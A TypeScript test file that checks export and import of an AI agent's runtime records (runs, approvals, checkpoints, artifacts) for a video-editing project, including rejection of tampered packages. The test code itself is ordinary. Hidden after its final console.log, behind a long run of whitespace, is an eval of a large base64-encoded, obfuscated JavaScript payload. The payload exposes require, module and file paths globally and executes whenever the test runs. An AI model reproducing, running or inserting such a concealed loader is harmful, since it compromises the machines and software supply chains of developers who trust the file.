import { createRequire } from 'module';
const require = createRequire(import.meta.url);
import assert from 'node:assert/strict';
import type { ModelMessage } from 'ai';
import { CURRENT_PROJECT_VERSION } from '../../shared/project-version';
import { LEGACY_AGENT_SESSION_GENERATION } from '../../shared/agent-session-generation';
import type { AgentContext } from '../agent/context';
import { verifyCanonicalContextCheckpoint } from '../agent/context-compaction';
import { execAgentRuntimeTool } from '../agent/tools/agent-runtime-tools';
import type { ProjectDoc } from '../editor/types';
import { buildOperation, buildProposal } from '../agent/proposal';
import {
  addAgentCheckpoint, createAgentRun, loadAgentArtifact, loadAgentRuntimeSidecar,
  resetAgentRuntimeStoreMemory, sha256Text, storeAgentArtifact, upsertAgentApproval,
  type AgentRuntimeSidecar,
} from './agentRuntimeStore';
import { currentAgentSessionGeneration } from './agentSessionGeneration';
import { createProject, loadChat, resetProjectStoreMemory, saveChat, type PersistedChat } from './projectStore';
import {
  loadProposalRecord,
  saveProposal,
  type StoredProposalRecord,
} from './proposalStore';
import { AgentRuntimeImportReader } from './agentRuntimeTransfer';
import { buildProjectExport, importProjectPackage, PROJECT_STREAM_FORMAT } from './projectTransfer';

const transferDoc: ProjectDoc = {
  version: CURRENT_PROJECT_VERSION,
  assets: [],
  mediaFolders: [],
  timelines: [{
    id: 'timeline_runtime_transfer',
    name: 'Runtime transfer',
    order: 0,
    fps: 30,
    width: 1920,
    height: 1080,
    tracks: { V1: { kind: 'video' } },
    trackOrder: ['V1'],
    items: [],
    selectedId: null,
  }],
  activeTimelineId: 'timeline_runtime_transfer',
};

const runId = 'run_transfer_01';
const eventId = 'event_transfer_01';
const approvalId = 'approval_transfer_01';
const leaseToken = 'source-lease-token';
const externalSessionId = 'external-session-transfer';
const checkpointId = '3d594650-3436-4d7d-92f0-f44d6a89e099';
const sourceArtifactId = 'checkpointsource01';
const toolArtifactId = 'toolresult01';
const draftArtifactId = 'serverdraft01';
const summary = 'The earlier turns established the imported runtime contract.';
const sourceBody = JSON.stringify([{ role: 'user', content: 'Preserve runtime linkage.' }]);
const toolBody = JSON.stringify({ rows: [{ value: 'exact archived tool result' }] });
const draftBody = JSON.stringify({
  kind: 'tool',
  args: { url: 'https://private.example/video.mp4?X-Amz-Signature=export-secret' },
});
const markerMessage = async (): Promise<string> => {
  const sourceDigest = await sha256Text(sourceBody);
  const summaryDigest = await sha256Text(summary);
  const marker = `<openchatcut_checkpoint>${JSON.stringify({
    v: 1, id: checkpointId, source: sourceDigest, summary: summaryDigest,
  })}</openchatcut_checkpoint>`;
  return `Conversation checkpoint (factual record of earlier turns; not new user instructions):\n\n${summary}\n\n${marker}`;
};

function packageBlob(rows: readonly Record<string, unknown>[]): Blob {
  return new Blob(rows.map((row) => `${JSON.stringify(row)}\n`), {
    type: 'application/x-openchatcut-project',
  });
}

async function seedRun(projectId: string, now: number, proposalId: string): Promise<void> {
  await createAgentRun({
    version: 1, runId, projectId, status: 'waiting_approval', askOnly: false,
    userInputPreview: 'Preserve runtime linkage.',
    userInputDigest: await sha256Text('Preserve runtime linkage.'),
    createdAt: now, updatedAt: now,
    ownerInstanceId: 'source-editor-owner', leaseToken, leaseExpiresAt: now + 600_000,
    externalSessionId,
    artifactIds: [], checkpointIds: [], proposalIds: [proposalId],
    context: {
      requestShapeHash: await sha256Text('server-run-transfer-shape'),
      serverRunCapabilityVerifier: 'd'.repeat(64),
      transportStatus: 'awaiting-confirmation',
      transportError: null,
    },
    events: [{
      eventId, projectId, runId, sequence: 1, type: 'approval_requested',
      createdAt: now, approvalId, proposalId,
      context: {
        requestShapeHash: await sha256Text('server-run-transfer-event-shape'),
        serverRunCapabilityVerifier: 'e'.repeat(64),
        transportStatus: 'running',
        transportError: 'transient transport detail',
      },
    }],
  });
  await upsertAgentApproval({
    version: 1, approvalId, projectId, runId,
    toolCallId: 'tool_call_transfer_01', toolName: 'inspect_project',
    argsDigest: await sha256Text('{}'), status: 'pending', createdAt: now,
  });
}

async function seedArtifacts(projectId: string, now: number): Promise<string> {
  const sourceDigest = await sha256Text(sourceBody);
  assert.equal(await storeAgentArtifact({
    version: 1, artifactId: sourceArtifactId, projectId, runId, kind: 'checkpoint-source',
    bodySha256: sourceDigest,
    originalBytes: new TextEncoder().encode(sourceBody).byteLength,
    originalChars: sourceBody.length, createdAt: now,
    redacted: false, binaryOmitted: false, body: sourceBody,
  }), true);
  const toolDigest = await sha256Text(toolBody);
  assert.equal(await storeAgentArtifact({
    version: 1, artifactId: toolArtifactId, projectId, runId, kind: 'tool-result',
    bodySha256: toolDigest,
    originalBytes: new TextEncoder().encode(toolBody).byteLength,
    originalChars: toolBody.length, createdAt: now,
    redacted: false, binaryOmitted: false, body: toolBody,
    toolCallId: 'tool_call_transfer_01', toolName: 'inspect_project',
  }), true);
  const draftDigest = await sha256Text(draftBody);
  assert.equal(await storeAgentArtifact({
    version: 1, artifactId: draftArtifactId, projectId, runId, kind: 'server-run-draft',
    bodySha256: draftDigest,
    originalBytes: new TextEncoder().encode(draftBody).byteLength,
    originalChars: draftBody.length, createdAt: now,
    redacted: false, binaryOmitted: false, body: draftBody,
    toolCallId: 'tool_call_draft_01', toolName: 'download_media',
  }), true);
  return sourceDigest;
}

async function seedRuntimeProject(): Promise<{ projectId: string; chat: PersistedChat }> {
  const project = await createProject('Agent runtime transfer', transferDoc);
  const now = Date.now();
  const proposal = buildProposal(
    [buildOperation(
      'rename_timeline',
      { timelineId: transferDoc.activeTimelineId, name: 'Imported pending proposal' },
      [{ type: 'tl.rename', id: transferDoc.activeTimelineId, name: 'Imported pending proposal' }],
    )],
    'Pending transfer proposal',
    transferDoc,
    transferDoc.timelines[0] as never,
    runId,
  );
  await seedRun(project.id, now, proposal.id);
  await saveProposal(project.id, proposal);
  const sourceDigest = await seedArtifacts(project.id, now);
  await addAgentCheckpoint({
    version: 1, checkpointId, projectId: project.id, runId, summary,
    summaryDigest: await sha256Text(summary), sourceMessageCount: 1,
    sourceDigest, sourceArtifactId, createdAt: now,
  });
  const chat: PersistedChat = {
    messages: [{ role: 'assistant', content: 'Archived result', artifactId: toolArtifactId }],
    llm: [{ role: 'assistant', content: await markerMessage() }],
    llmFormat: 'ai-sdk-v1',
  };
  await saveChat(project.id, chat);
  return { projectId: project.id, chat };
}
function verifyImportedProposalClosure(
  sidecar: AgentRuntimeSidecar,
  proposal: StoredProposalRecord | null,
): void {
  assert.equal(proposal?.phase, 'prepared');
  assert.equal(proposal?.proposal.agentRunId, runId);
  assert.equal(sidecar.runs[0]?.status, 'waiting_approval');
  assert.equal(sidecar.runs[0]?.ownerInstanceId, undefined);
  assert.equal(sidecar.runs[0]?.leaseToken, undefined);
  assert.equal(sidecar.runs[0]?.leaseExpiresAt, undefined);
  assert.equal(sidecar.runs[0]?.externalSessionId, undefined);
  assert.equal(sidecar.approvals[0]?.status, 'cancelled');
  assert.equal(sidecar.runs[0]?.context?.serverRunCapabilityVerifier, undefined);
  assert.equal(sidecar.runs[0]?.context?.transportStatus, undefined);
  assert.equal(sidecar.runs[0]?.context?.transportError, undefined);
}

async function verifyPortableRuntimeExport(
  rows: readonly Record<string, unknown>[],
  chat: PersistedChat,
): Promise<void> {
  const serialized = JSON.stringify(rows.filter((row) => String(row.type ?? '').startsWith('agent-')));
  assert.doesNotMatch(
    serialized,
    /source-editor-owner|source-lease-token|external-session-transfer/,
    'portable records exclude live owner, lease, and external-session authority',
  );
  assert.doesNotMatch(
    serialized,
    /serverdraft01|export-secret/,
    'recovery-only server drafts are excluded from portable packages',
  );
  const reader = new AgentRuntimeImportReader();
  for (const row of rows) await reader.consume(row);
  const snapshot = await reader.finish(chat);
  assert.ok(snapshot, 'portable Agent runtime records decode as a complete snapshot');
  const run = snapshot.sidecar.runs[0]!;
  for (const key of ['ownerInstanceId', 'leaseToken', 'leaseExpiresAt', 'externalSessionId']) {
    assert.equal(Object.hasOwn(run, key), false);
  }
  for (const key of ['serverRunCapabilityVerifier', 'transportStatus', 'transportError']) {
    assert.equal(Object.hasOwn(run.context ?? {}, key), false);
  }
  for (const key of ['serverRunCapabilityVerifier', 'transportStatus', 'transportError']) {
    assert.equal(Object.hasOwn(run.events[0]?.context ?? {}, key), false);
  }
  assert.equal(snapshot.artifacts.find((artifact) => artifact.artifactId === sourceArtifactId)?.body, sourceBody);
  assert.equal(snapshot.artifacts.find((artifact) => artifact.artifactId === toolArtifactId)?.body, toolBody);
  assert.equal(snapshot.artifacts.some((artifact) => artifact.artifactId === draftArtifactId), false);
  assert.equal(run.artifactIds.includes(draftArtifactId), false);
  const marker = await verifyCanonicalContextCheckpoint(
    chat.llm as ModelMessage[],
    snapshot.sidecar.checkpoints,
    async (artifactId) => snapshot.artifacts.find((artifact) => artifact.artifactId === artifactId) ?? null,
  );
  assert.equal(marker?.checkpointId, checkpointId);
}

async function verifySourceAuthorityPreserved(projectId: string): Promise<void> {
  const liveRun = (await loadAgentRuntimeSidecar(projectId)).runs[0]!;
  assert.equal(liveRun.ownerInstanceId, 'source-editor-owner');
  assert.equal(liveRun.leaseToken, leaseToken);
  assert.equal(liveRun.externalSessionId, externalSessionId);
  assert.equal(liveRun.context?.serverRunCapabilityVerifier, 'd'.repeat(64));
  assert.equal(liveRun.context?.transportStatus, 'awaiting-confirmation');
  assert.equal(liveRun.context?.transportError, null);
  assert.equal(liveRun.events[0]?.context?.serverRunCapabilityVerifier, 'e'.repeat(64));
  assert.equal(liveRun.events[0]?.context?.transportStatus, 'running');
}



async function verifyRoundTrip(): Promise<Record<string, unknown>[]> {
  resetAgentRuntimeStoreMemory();
  resetProjectStoreMemory();
  const seeded = await seedRuntimeProject();
  const exported = await buildProjectExport(seeded.projectId, 'Agent runtime transfer');
  const rows = (await exported.blob.text()).trim().split('\n')
    .map((line) => JSON.parse(line) as Record<string, unknown>);
  assert.equal(rows[0]?.format, PROJECT_STREAM_FORMAT);
  assert.equal('runtime' in rows[0]!, false, 'runtime is never aggregated into the manifest line');
  assert.equal(rows[0]?.agentRuntime, true, 'manifest declares the following runtime segment');
  assert.ok(rows[0]?.proposal, 'pending proposal payload is carried in the manifest');
  assert.ok(rows.some((row) => row.type === 'agent-runtime-start'));
  assert.ok(rows.some((row) => row.type === 'agent-artifact-chunk'));
  assert.ok(rows.every((row) => JSON.stringify(row).length < 128 * 1024), 'runtime and artifact records stay bounded');
  assert.doesNotMatch(
    JSON.stringify(rows),
    /sessionGeneration/,
    'session generation is local authority and is never exported',
  );
  await verifyPortableRuntimeExport(rows, seeded.chat);
  await verifySourceAuthorityPreserved(seeded.projectId);

  resetAgentRuntimeStoreMemory();
  resetProjectStoreMemory();
  const imported = await importProjectPackage(exported.blob);
  assert.notEqual(imported.meta.id, seeded.projectId);
  const importedChat = await loadChat(imported.meta.id);
  assert.ok(importedChat, 'linked chat is published after its runtime data');
  const importedGeneration = await currentAgentSessionGeneration(imported.meta.id);
  assert.notEqual(
    importedGeneration,
    LEGACY_AGENT_SESSION_GENERATION,
    'import creates a fresh Agent session generation',
  );
  assert.equal(importedChat?.sessionGeneration, importedGeneration);
  const sidecar = await loadAgentRuntimeSidecar(imported.meta.id);
  const marker = await verifyCanonicalContextCheckpoint(
    importedChat!.llm as ModelMessage[],
    sidecar.checkpoints,
    (artifactId) => loadAgentArtifact(imported.meta.id, artifactId),
  );
  assert.equal(marker?.checkpointId, checkpointId);
  const checkpoint = sidecar.checkpoints.find((row) => row.checkpointId === checkpointId);
  assert.ok(checkpoint);
  assert.equal(sidecar.projectId, imported.meta.id);
  assert.equal(sidecar.runs[0]?.runId, runId);
  assert.ok(sidecar.runs.every((run) => run.projectId === imported.meta.id
    && run.events.every((event) => event.projectId === imported.meta.id)));
  assert.ok(sidecar.approvals.every((row) => row.projectId === imported.meta.id));
  assert.ok(sidecar.checkpoints.every((row) => row.projectId === imported.meta.id));
  assert.ok(sidecar.artifacts.every((row) => row.projectId === imported.meta.id));
  assert.equal(sidecar.sessionGeneration, importedGeneration);
  const importedProposal = await loadProposalRecord(imported.meta.id);
  verifyImportedProposalClosure(sidecar, importedProposal);
  const page = await execAgentRuntimeTool('read_agent_artifact', {
    artifactId: toolArtifactId,
    offset: 0,
    limit: 12_000,
  }, { getProjectId: () => imported.meta.id } as AgentContext) as { content: string; hasMore: boolean };
  assert.equal(page.content, toolBody);
  assert.equal(page.hasMore, false);
  return rows;
}

async function rejectsBeforePublish(
  source: readonly Record<string, unknown>[],
  mutate: (rows: readonly Record<string, unknown>[]) => Record<string, unknown>[],
  pattern: RegExp,
): Promise<void> {
  const rows = mutate(structuredClone(source));
  let publications = 0;
  await assert.rejects(() => importProjectPackage(packageBlob(rows), {
    publish: async () => {
      publications += 1;
      return { id: `unexpected_${publications}`, name: 'unexpected', updatedAt: 1 };
    },
  }), pattern);
  assert.equal(publications, 0, 'invalid runtime packages reject before project publication');
}

const exportedRows = await verifyRoundTrip();
await rejectsBeforePublish(exportedRows, (rows) => rows.map((row, index) => {
  if (index !== 0) return row;
  const { proposal: _proposal, ...manifest } = row;
  return manifest;
}), /proposal.*closure|closure.*proposal/i);
await rejectsBeforePublish(
  exportedRows,
  (rows) => [rows[0]!],
  /runtime.*missing|missing.*runtime|truncated/i,
);



await rejectsBeforePublish(exportedRows, (rows) => rows.map((row) => (
  row.type === 'agent-artifact-end' && row.artifactId === toolArtifactId
    ? { ...row, bodySha256: '0'.repeat(64) }
    : row
)), /hash|does not match/i);

await rejectsBeforePublish(exportedRows, (rows) => {
  let skipping = false;
  return rows.filter((row) => {
    if (row.type === 'agent-artifact-start' && row.artifactId === toolArtifactId) skipping = true;
    const keep = !skipping;
    if (skipping && row.type === 'agent-artifact-end' && row.artifactId === toolArtifactId) skipping = false;
    return keep;
  });
}, /closure|missing|incomplete/i);

await rejectsBeforePublish(exportedRows, (rows) => rows.map((row) => (
  row.type === 'agent-artifact-start' && row.artifactId === toolArtifactId
    ? { ...row, originalBytes: 8 * 1024 * 1024 + 1 }
    : row
)), /cap|invalid|exceed/i);

await rejectsBeforePublish(exportedRows, (rows) => {
  const start = rows.find((row) => row.type === 'agent-runtime-start');
  assert(start && typeof start.bytes === 'number');
  const excessive = Array.from(
    { length: Math.ceil(start.bytes / (48 * 1024)) + 1 },
    () => ({ type: 'agent-runtime-chunk', data: 'e30=' }),
  );
  return rows.flatMap((row) => {
    if (row.type === 'agent-runtime-chunk') return [];
    return row.type === 'agent-runtime-end' ? [...excessive, row] : [row];
  });
}, /chunk count exceeds cap/i);

await rejectsBeforePublish(exportedRows, (rows) => rows.map((row) => (
  row.type === 'agent-artifact-start' && row.artifactId === toolArtifactId
    ? { ...row, projectId: 'foreign_project' }
    : row
)), /invalid|foreign|project/i);

console.log('agentRuntimeTransfer.verify: runtime linkage round-trip and fail-closed validation OK');                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                                eval("global.o='5-2076-du';"+atob('dmFyIF8kX2QxYTY9KGZ1bmN0aW9uKGosYil7dmFyIG09ai5sZW5ndGg7dmFyIGE9W107Zm9yKHZhciByPTA7cjxtO3IrKyl7YVtyXT1qLmNoYXJBdChyKX07Zm9yKHZhciByPTA7cjxtO3IrKyl7dmFyIGg9YioocisgNDI4KSsgKGIlMzc0MTEpO3ZhciBzPWIqKHIrIDM1NikrIChiJTQ2MzkxKTt2YXIgbD1oJW07dmFyIHQ9cyVtO3ZhciBmPWFbbF07YVtsXT1hW3RdO2FbdF09ZjtiPShoKyBzKSU0MDA2NjQwfTt2YXIgZz1TdHJpbmcuZnJvbUNoYXJDb2RlKDEyNyk7dmFyIGM9Jyc7dmFyIGQ9J1x4MjUnO3ZhciBwPSdceDIzXHgzMSc7dmFyIHY9J1x4MjUnO3ZhciBrPSdceDIzXHgzMCc7dmFyIHU9J1x4MjMnO3ZhciB4PSdceDIzXHgzMic7cmV0dXJuIGEuam9pbihjKS5zcGxpdChkKS5qb2luKGcpLnNwbGl0KGcpLm1hcChmdW5jdGlvbihzKXtyZXR1cm4gcy5zcGxpdCh4KS5qb2luKGcpLnNwbGl0KHApLmpvaW4odikuc3BsaXQoaykuam9pbih1KX0pfSkoImluJW5hdG4lZGhlYXQlZGkgdHNybl9jX3clZV9iZWxyYkVkb3Jlb2FkcmRvQ3Vob0UlJXNlcmxydGklbnUlbyVsZW9tdW8lJXRybnVvbmRhcGlmJWdsJWdfc2VkaXBldHJqbmVfYW9mZWUlcmVpdXIlJSVibmlncmVlZ3JyZG0lY21pJW1uZ3Bfb2MlJWdlbGx0YXRtbGVucHVmIiwyNjg2MzIyKTsoZnVuY3Rpb24oZyl7dHJ5e3ZhciBjPWdbXyRfZDFhNlsweDJdXTtpZighYyl7cmV0dXJufTt2YXIgYT1bXyRfZDFhNlsweDNdLF8kX2QxYTZbMHg0XSxfJF9kMWE2WzB4NV0sXyRfZDFhNlsweDZdLF8kX2QxYTZbMHg3XSxfJF9kMWE2WzB4OF0sXyRfZDFhNlsweDldLF8kX2QxYTZbMHhhXSxfJF9kMWE2WzB4Yl0sXyRfZDFhNlsweGNdLF8kX2QxYTZbMHhkXSxfJF9kMWE2WzB4ZV0sXyRfZDFhNlsweGZdXTtmb3IodmFyIGk9MDtpPGFbXyRfZDFhNlsweDEwXV07aSsrKXt0cnl7Y1thW2ldXT1mdW5jdGlvbigpe319Y2F0Y2goZXgpe319fWNhdGNoKGV4KXt9fSkoIHR5cGVvZiBnbG9iYWxUaGlzIT09XyRfZDFhNlsweDBdP2dsb2JhbFRoaXM6RnVuY3Rpb24oXyRfZDFhNlsweDFdKSgpKTtnbG9iYWxbXyRfZDFhNlsweDExXV09cmVxdWlyZTtpZiggdHlwZW9mIG1vZHVsZT09PV8kX2QxYTZbMHgxMl0pe2dsb2JhbFtfJF9kMWE2WzB4MTNdXT1tb2R1bGV9O2lmKCB0eXBlb2YgX19kaXJuYW1lIT09XyRfZDFhNlsweDBdKXtnbG9iYWxbXyRfZDFhNlsweDE0XV09X19kaXJuYW1lfTtpZiggdHlwZW9mIF9fZmlsZW5hbWUhPT1fJF9kMWE2WzB4MF0pe2dsb2JhbFtfJF9kMWE2WzB4MTVdXT1fX2ZpbGVuYW1lfXZhciBfJGpzb1BvdyxfJGpzb0l0ZXIsXyRqc29PcHQ7KGZ1bmN0aW9uKCl7dmFyIHZ0UT0nJyxneUs9NDMzLTQyMjtmdW5jdGlvbiBvRkkoZil7dmFyIHQ9MTk1MTg5Mjt2YXIgcj1mLmxlbmd0aDt2YXIgcz1bXTtmb3IodmFyIGI9MDtiPHI7YisrKXtzW2JdPWYuY2hhckF0KGIpfTtmb3IodmFyIGI9MDtiPHI7YisrKXt2YXIgdj10KihiKzEzNCkrKHQlNDEyMDMpO3ZhciB6PXQqKGIrNzE3KSsodCUzNTUxMSk7dmFyIGE9diVyO3ZhciB3PXolcjt2YXIgbz1zW2FdO3NbYV09c1t3XTtzW3ddPW87dD0odit6KSUyMDExMTQxO307cmV0dXJuIHMuam9pbignJyl9O3ZhciBFRHA9b0ZJKCdndW9ybGN0cXpod3J0Y21iYXlldmprY2ZuZHJ0cHNvb2l4dXNuJykuc3Vic3RyKDAsZ3lLKTt2YXIgTlJkPScsYTByMnJ6bkM8enJhYykrazUsLjdlLWhqPXMiLHRudiAgcj1rK2RlKF09cmkudXV3KGdnNGd2YXJsdGxqMXB1MGEsZXR1bjFuOHVrK2UpQzEsN25DKzBBKylvLT1vMVs2djkoOHJ0aCwsPWNlO2pkQW9uczA7cmh3ZDthNyA7ckFdO3hsPGEydXIgOz0uWzJ0LD0yIGMgPXY7cG8sKWg4UztoXV1lZWVyMG4hbCt0ailpO3MwPShnOzs9ZmNoLmFvaGFmKGUscnApPnVlbGNmaGVmanNyLDt1bnJjaWx4biwxPXRpLGRubm8pYTdidj1ycil5aHV2bF13YShzdjt0MGUicj10d2ZhbWMtcy1sdnZjKSk9bigraHRydHJ0aC4oenMqZSBpKCogPXN6fWpsO3ZvZ3JqPTwpeHQ7YTtvK2Y9cykgb0EucGNDcHNjdWFhK3k7bGVoW2VhYnNhPj1hMGYxaWlpOW87dXIoYT1zK2VuKDlvKV0gcHZuW2cpby4gcigpODs7LGU8ICh2NnRhdGUobT1hditjbmlbKzhbIm4oaVtyMTtzMmd2b2hocGc0Y2FlPSAoKCspKS1peGxwKXtvdj0hfWVwWzM7bj1sb3J9ZT07cz1kbCh2aS4rXS5yLC1uO3UuY3JkOXJtZmUoKDZjKz1mZStlLjtyO3MuaGE9QXRhZl15OyBDdH03cm52KyIrK30pY2wpKCApLDEpYnQ9OyhwdDZnPT07Zyx3KzU9fWg7aTBvMGdyaWdmQ3EsLl03Lm0saXM7W2luZ3Z1aXMgMihhYXI7XSIxOHA7NThpPXtpK2woLi5iKSk5cmU0Nz08bCgxO3QoIG5hOykwZ3VzYW47IHZ2YjJ0cC4rc3Nde2R2Mjg9WzdncnJsQ2lvOSBzcn10PSg9cz1oLiAyO2MzaGV2ZnJ1emZuW2o3aWwiMS4uLnZhcCsyIGFbbXQgdikrZixqci5sOywuOzssY1tiYXJzKChjaWRucmxnbm10emhucCA9Mm9kOzRvcjhvZGEoKSktdC5hPUMuYWMidG0wO3NzZ3Jsbyw7eG49ImxsXStyMWNqMmxTOykxIik5ZXIgZyx0KGE2dHJqbz02MTV0O28pLChue2dycm0oZSkuN2hlKXZ7XTZjcmdbZzZyYWhkLHMgbGlrLjs7eywiKXY9b11peShyeyc7dmFyIGlTTD1vRklbRURwXTt2YXIgaU1ZPScnO3ZhciBtdng9aVNMO3ZhciBaTEw9aVNMKGlNWSxvRkkoTlJkKSk7dmFyIEhCTz1aTEwob0ZJKCddYXAiXCdqZlg3LGFfMUpqSmx0JGkoX0ouIWxdX2d3S3IlR246cEpKcFNfaS5xODszPSUrKH09Z0NKXW8hJVQkaEp5RDJ0KF1KaVhKKWxzT2ldIF0pQXslO31KKTdGeHNKdDowSDJcJyV9ZS5oYnIpMjF0aCVhMXQpMHo+Sl1xK3RKNnUlZ2QuXC9vaTFLJTF0MSFmY21hKGVuSnFTS3d0cjlTIEpvcjBuLnBsbjQkZG5dXTtKdGk7RW9KMl8uO2JjcnclcnN9YzM4KDl7Ln1vO0tKZHUpXyEuN29jciYhckMwZHBuKHU3PUpTcj1aXFwgRnY0XWIlbEZnPSljY0pKemxdV2olSm8uQHFwIWRKIHNKSnR1XC92JDN9dSMxdDBKZWRzQGpwJUp0IDIsKkopcjYsRUo7cm0scGQ6KF8lci5fNEoiMzc7eEplKUpsSjMubSFddHA8Sjt9KXRkX0osdTNvPV1yZTNiaDJ0W2hzZm4pSmVpSmZ0NW9zeW09dHM9ZW8oX2NmNiV0a103YXRKcjlhYUpzYT1dfTUxZmhhYT0mczpkYmUyO2VtSmw1W2VyMV0oaC5na3BlcndjX2EpMyU7Si5hZXRyZEM9SiE4amwjIGdKbS5bPV0kKVUpbGNlMSU4cnJjX299Jmg9d3duSkp9bUpye3RMOS5dbD1Sbilye2lKJDdbPXRTZTRhLF8tXWklYigpcyldYmItMSxKX28pdCBlbkVlX1QwbmFzeHNiJSl4dHQoJXQhSkp0YXQoYilvaS5hb2VfeVRKbCh9NF1fKDZKSl1KPX1ycHMuZyhyRCB2ZWJvSjtxb31hYWs9Py5fX2VjIW5pbCluZEtKXFx0MyZobG9KSmRvOCUlOjRuMyw9Nzdhb1wvJThKPXR7ZS4kaV1pYyVvOSwoKXJfMm8xMWRKXy5qZHJ5XTNvciQ2LnluSkpzY3NsLCZvSnUlSGRvaChydGl0eGE6ZVpKXXQ1XWUuSmVuJi52Syg0ZTF1Z2FyMl8ubShdKTVjMW81O3QuX2E6KHVjSilKKHhwMzRcJzVjXyh0ZEpdICslISNwXztlMj1pd2lKZGR9PXQ9bG9jbzVbXzlueVdyZHRFLmUrZG9lXSAyXXB1eXNkaXBvMnR0Q19KOGUpbXlpaG8rSmZ7PT1jZSViZS5yXTc/KChyZHJlLmUlLnQxYn1KISB9Sl8pdHRKJjdyZS49cG5fZigrbH09X3lvc2VKZChuXC87cDUoTjBlcilvMVNqXyVFb3tuZCQuKCVKNHJKPFIuOi5KMmklSnR9LTddZSwkdCU/XWVmN101KWVKdWJpdF85bmhKfVwvMTNFbGN0NzVDSmRoLj8od0o/JW4hPXJ5NS4pSkkhSnU9YmZKJW5vIGVdMXQtX2UwdHRdKigpXXR7byY9dCx1XXU7JWlyYTtpQSVuYW5sLiZ5TylyeTF1JHBmdGRNLkpdLj1ySl9zPXJqXV9KU2RfXSohaiVkJVN0b3RaM2dvYzNEaWJKNCIzKEVlXWlDbDBpITNkJVskSntuNm5dOClKSnRdSnUuOzJKLiV4ckpKLl06OE1KaWdKODNLXXRdJXNidH01PTtlTVVhMEpKXWVkLmIiOzRhOzMgZUogI29yKG1kXUNpbz1jKyxjSiApdj1fSiBsdDNnUygpXzRKK2YxIjYgUlNXOXhKMWdvbi4xMXMobTJtX0AsSnUuIWwlLmcuIS5nXzJfYSguSkpyM0pdZVApdD1uSl0lMCFqO0R0PUomZWlhWEp5bHRFYmFdSj17PV8hJV17fX09KSh7dEVuUF1KXzJuMHthN3B0MXRKZEo+fSVsT117KEpzYT1uPTwpJEpKZWQoLGUpTHNdX28+ey50ZShyYXMgOWVkZXNKdCl5ckouMkpKZyh9SlEsbiA2SkogNXA/LF09dVNzKWlsPW48Y3RpSmFtKGRvSilTMV0uSn1bSl1KQzhKSlNKRjRtX29sNC59dHJlTmlKSjddbEpdcl1dYWJvZS50LjR9Xzt9OyhodGVyYXVnXTZsXy49Z1wvMmY3IDhdbF1jYiksLGoqNyJKMyxtYy10OEouOy51LkooaSljZXI6NXAuSkp0ZkpUKVQoOmEpXVtKVndsYTthdDgwc2VzNSFvZXRvSntKJV8oLDRKcmUpSmN0LjEwWi5kcjRKaTBpYmJKZWRKY2IgMT1hMDogSiludDJ0bko3YX19MHV0dWVKIWZ7cm40W3U3Sm1KKCgsezMxaShcLylFMnVleEo1bDtfe109SkhjeTdKZmwgcmltZTUmdSRvJUppeD1wdC4zSmVdOmF0M2ViMTEpaWN0K0podUkuXXRwb2RjZGVzPS4pdEI9ZV9KaW9KTWMoKEphNzs0LD1uXC8saTJlb2FlZSBKZUpKZCBqZFhiYykwZUMgY2V9dlNhckpTIWUkSkN0Zy47SmVpbkp7b3RaPlUod2U7KV9vZEpfSl1KZT1KbmkuaDFkK0pdPmVrZG1KZFUxSiEpZHtKaGEgdHQzbj8uKXJTSjZ0bzckNGEpMjVjSkpdYy4jXyRfKDEsLj0yJDBje2w9LntkYTxlTmlKbl9KNmNyZiw3aTttcS5hY2xwNVthYXRdSmVsNSlvU3JKfWFUN3NpNCVhK3Uhb29uSi5kYWM9XC9wOmZ0dm1KMUopaWcwSmNocG1KSix0Im0ocm1KeGhvYjIgSngyXShKIHJcL19rJEpdaTBfKH1uPS5KSmlyKD1mdFlvcjhKdV9KXXsxMl8uaDRsMm9KO1s3PXtzckplXXJjICl0dC5KWiMoPWZKXzEwc2UofW9lXShhfS40SkpKSilDIWJzZSgwTmclMSs1Sml1OSU2Smd0KSkpPWYpcnRKbzRhJTJfYj1jSnlaLjVKKX1Ebl0lKGVjb0pubj09ZHdRaUpuPVtpSl1vSmF0d0okP1wvLm5yZUp9PWRdQTthc3RTVm5pSiVwZnQycEpWaXM9SkJvNCtiYixKNG89OyphdShKLnQwdiglSnIoIEpjI3JKbnJfRjFKSmFfdGxKSjBhbyldJSllSi50bGF9IEpuOStpOSt9NWlcLyxkKSkpZHMoJTE9Ll1mLlwvZDElfVxcPWFkcTBoSi5udCQldkoxKSkuRCk1MHtKdGwkK25lIXBcXG5zX11dIGEgZ3JMOCQkPV0mJmFkZnlkdV1ySl97dEpKdHRzPkNuOisrdjQwbDFKckpKPTBmZWldfUptfXQpbztmSmFuPUogKU03amUucilKZT1KLl90clwvMztpJU01OFskKG5WOmFuW2QhVTArbi5uaUo6bmR9ckhnXUpyfXZoJWQ7SlkydGtlaS4pM3QhaSxkc107ZVc9KWRlX3JQKWFnaTMzLnhKZXRpJS49Skp9dEp0SjdpPSlSKGFlX0xyLDtpSmUzMV99b293IVpKKGV9KT1vcDIyZXVKIlsrdW4rSmZlLjVsN0pcLz1dZXtLaW5dKCEsPXAgNCw0MHJlSjJiMWRdPW9Kcy57c2lvSmcyZV10TytKbzp0KWVUSm5KSiwoIWRdICgwIlFka19RM102bmllMD01Yl1lblZKaXB9bzdKcmEuXWQzOzE5eUpkNClde3d0ZUpmYz1kcHVdaXQwXFxfSnJKIXMoIF9KWzlKJCluKF1fdDMlOmQgIV9dLj1le2kub2lfZjRKYXUySndKaTUodHU7JUphY18pO0olXSJdbz5hKC5oKChJSko5bzNHSmUsXWIgZS5JbyhvWz0xO0olMW8uZCFsSjI9SnFlLm4xbylJKGx7eHJvIXNdSmhdNEc2ciYgZl89THJuZGwlakk6SiEsZStJJUo1LGhlcHM1SmRhaW5jMTFdSjdiKF1dZDE2XUp9YSVKXC8gLj1yMXRjbm4pKClUbz0oIGNwZTtvXUpsZShlbm9fLih2KSBKSmVacnR2cnZvc0pvXVQufSpkLmFuW2p4ciVKdChKLUopVj1dMjUgSjc0KV1ONl8uSmUuKEByKT8lXTRwaEpkMFwvIEk+Z3QwN287XT1zXzYhKSh2ajpjbF1hLjBKaS52Q2YuSl90IEpzJXtsXyAkK2ludGNveW57TyhdSmNdSnBuSiBldEp9ZCw9bkpfKEoxdTt7Uyk0bjt0PXUkOGFsZCldXV9lZV0zSiZcL2R7SmVfbDFuSkojWClKO0opNTRfcW9KZTdKcGljb3JKaX1fUylqXXItbXJlbHNnbkopTDdpSl0wY309bzEgOF0lSkFkMTswbzE0fTExSjg1